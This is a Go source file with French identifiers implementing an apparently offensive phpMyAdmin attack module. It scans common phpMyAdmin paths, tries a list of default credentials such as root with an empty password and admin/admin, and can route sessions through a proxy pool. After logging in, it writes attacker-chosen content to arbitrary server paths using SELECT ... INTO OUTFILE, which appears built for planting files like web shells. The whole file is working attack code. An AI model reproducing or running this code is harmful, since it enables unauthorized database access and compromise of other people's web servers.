package pma

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"regexp"
	"strings"
	"time"
)

// CheminsPma liste les emplacements phpMyAdmin sondes.
var CheminsPma = []string{"/phpmyadmin/", "/phpMyAdmin/", "/pma/", "/mysql/", "/dbadmin/", "/myadmin/"}

var marquePma = regexp.MustCompile(`(?i)phpmyadmin`)
var champLoginPma = regexp.MustCompile(`(?i)name="pma_username"`)
var champJetonPma = regexp.MustCompile(`(?i)name="token"\s+value="([^"]+)"`)
var parametreDb = regexp.MustCompile(`[?&;]db=([A-Za-z0-9_%-]+)`)
var parametreServeur = regexp.MustCompile(`[?&;]server=(\d+)`)
var echecSqlPma = regexp.MustCompile(`(?i)already exists|can't create|access denied|you have an error in your sql|unknown database|#1064|#1044|#1045`)

// Identifiants est un couple utilisateur/mot de passe tente sur un phpMyAdmin ferme.
type Identifiants struct {
	Utilisateur string
	MotDePasse  string
}

// Candidats liste les identifiants par defaut essayes dans l'ordre.
var Candidats = []Identifiants{
	{"root", ""},
	{"root", "root"},
	{"root", "toor"},
	{"admin", "admin"},
	{"admin", ""},
}

// Client est le client HTTP utilise pour les sessions (pool de proxies, TLS).
// Laisser nil pour un acces direct.
var Client *http.Client

func nouveauClient() *http.Client {
	jar, _ := cookiejar.New(nil)
	if Client != nil {
		copie := *Client
		copie.Jar = jar
		copie.Timeout = 20 * time.Second
		return &copie
	}
	return &http.Client{Timeout: 20 * time.Second, Jar: jar}
}

// Accessible indique si la page est un phpMyAdmin exploitable : ouvert, ou
// ferme mais accessible avec un couple d'identifiants par defaut.
func Accessible(ctx context.Context, page string) bool {
	for _, id := range Candidats {
		if _, err := ouvrir(ctx, page, id); err == nil {
			return true
		}
	}
	return false
}

// ReglerIdentifiants place des couples "utilisateur:motdepasse" (separes par
// des virgules) en tete des candidats.
func ReglerIdentifiants(couples string) {
	var ajoutes []Identifiants
	for _, couple := range strings.Split(couples, ",") {
		couple = strings.TrimSpace(couple)
		if couple == "" {
			continue
		}
		utilisateur, motDePasse, _ := strings.Cut(couple, ":")
		ajoutes = append(ajoutes, Identifiants{utilisateur, motDePasse})
	}
	if len(ajoutes) > 0 {
		Candidats = append(ajoutes, Candidats...)
	}
}

// OuvertPma indique que phpMyAdmin repond sans formulaire d'authentification.
func OuvertPma(corps []byte) bool {
	return len(corps) > 0 && marquePma.Match(corps) && !champLoginPma.Match(corps)
}

type session struct {
	client  *http.Client
	base    string
	jeton   string
	serveur string
	db      string
}

func premier(m *regexp.Regexp, corps []byte) string {
	if trouve := m.FindSubmatch(corps); len(trouve) > 1 {
		return string(trouve[1])
	}
	return ""
}

func lirePage(ctx context.Context, client *http.Client, cible string) ([]byte, error) {
	demande, err := http.NewRequestWithContext(ctx, http.MethodGet, cible, nil)
	if err != nil {
		return nil, err
	}
	reponse, err := client.Do(demande)
	if err != nil {
		return nil, err
	}
	defer reponse.Body.Close()
	return io.ReadAll(io.LimitReader(reponse.Body, 512*1024))
}

func poster(ctx context.Context, client *http.Client, cible string, valeurs url.Values) ([]byte, error) {
	demande, err := http.NewRequestWithContext(ctx, http.MethodPost, cible, strings.NewReader(valeurs.Encode()))
	if err != nil {
		return nil, err
	}
	demande.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	reponse, err := client.Do(demande)
	if err != nil {
		return nil, err
	}
	defer reponse.Body.Close()
	corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 512*1024))
	if reponse.StatusCode >= 400 {
		return corps, fmt.Errorf("phpmyadmin en HTTP %d", reponse.StatusCode)
	}
	return corps, nil
}

// ouvrir ouvre une session, en tentant les identifiants fournis si la page en exige.
func ouvrir(ctx context.Context, page string, id Identifiants) (*session, error) {
	client := nouveauClient()
	corps, err := lirePage(ctx, client, page)
	if err != nil {
		return nil, err
	}
	if !marquePma.Match(corps) {
		return nil, fmt.Errorf("pas phpmyadmin")
	}
	base := page
	if i := strings.LastIndex(page, "/"); i > 8 {
		base = page[:i+1]
	}
	s := &session{client: client, base: base, serveur: "1"}
	if champLoginPma.Match(corps) {
		jeton := premier(champJetonPma, corps)
		if jeton == "" {
			return nil, fmt.Errorf("jeton absent")
		}
		if v := premier(parametreServeur, corps); v != "" {
			s.serveur = v
		}
		formulaire := url.Values{
			"pma_username": {id.Utilisateur},
			"pma_password": {id.MotDePasse},
			"server":       {s.serveur},
			"token":        {jeton},
		}
		corps, err = poster(ctx, client, base+"index.php", formulaire)
		if err != nil {
			return nil, err
		}
		if champLoginPma.Match(corps) {
			return nil, fmt.Errorf("identifiants refuses")
		}
	}
	s.jeton = premier(champJetonPma, corps)
	if s.jeton == "" {
		return nil, fmt.Errorf("jeton absent apres connexion")
	}
	if v := premier(parametreServeur, corps); v != "" {
		s.serveur = v
	}
	if v := premier(parametreDb, corps); v != "" {
		s.db = v
	}
	return s, nil
}

func (s *session) ecrire(ctx context.Context, dossier, nom string, contenu []byte) error {
	requete := fmt.Sprintf("SELECT '%s' INTO OUTFILE '%s%s' FIELDS ESCAPED BY ''", echapperPrepare(contenu), dossier, nom)
	formulaire := url.Values{
		"token":     {s.jeton},
		"server":    {s.serveur},
		"db":        {s.db},
		"sql_query": {requete},
	}
	corps, err := poster(ctx, s.client, s.base+"index.php?route=/sql", formulaire)
	if err != nil {
		return err
	}
	if echecSqlPma.Match(corps) {
		return fmt.Errorf("requete refusee par phpmyadmin")
	}
	return nil
}

// EcrirePmaAvec tente l'ecriture avec un couple d'identifiants precis.
func EcrirePmaAvec(ctx context.Context, page string, id Identifiants, dossier, nom string, contenu []byte) error {
	s, err := ouvrir(ctx, page, id)
	if err != nil {
		return err
	}
	return s.ecrire(ctx, dossier, nom, contenu)
}

// EcrirePma tente d'ecrire le fichier par une requete SQL, en essayant les identifiants par defaut.
func EcrirePma(ctx context.Context, page, dossier, nom string, contenu []byte) error {
	var dernier error
	for _, id := range Candidats {
		if err := EcrirePmaAvec(ctx, page, id, dossier, nom, contenu); err == nil {
			return nil
		} else {
			dernier = err
		}
	}
	return dernier
}
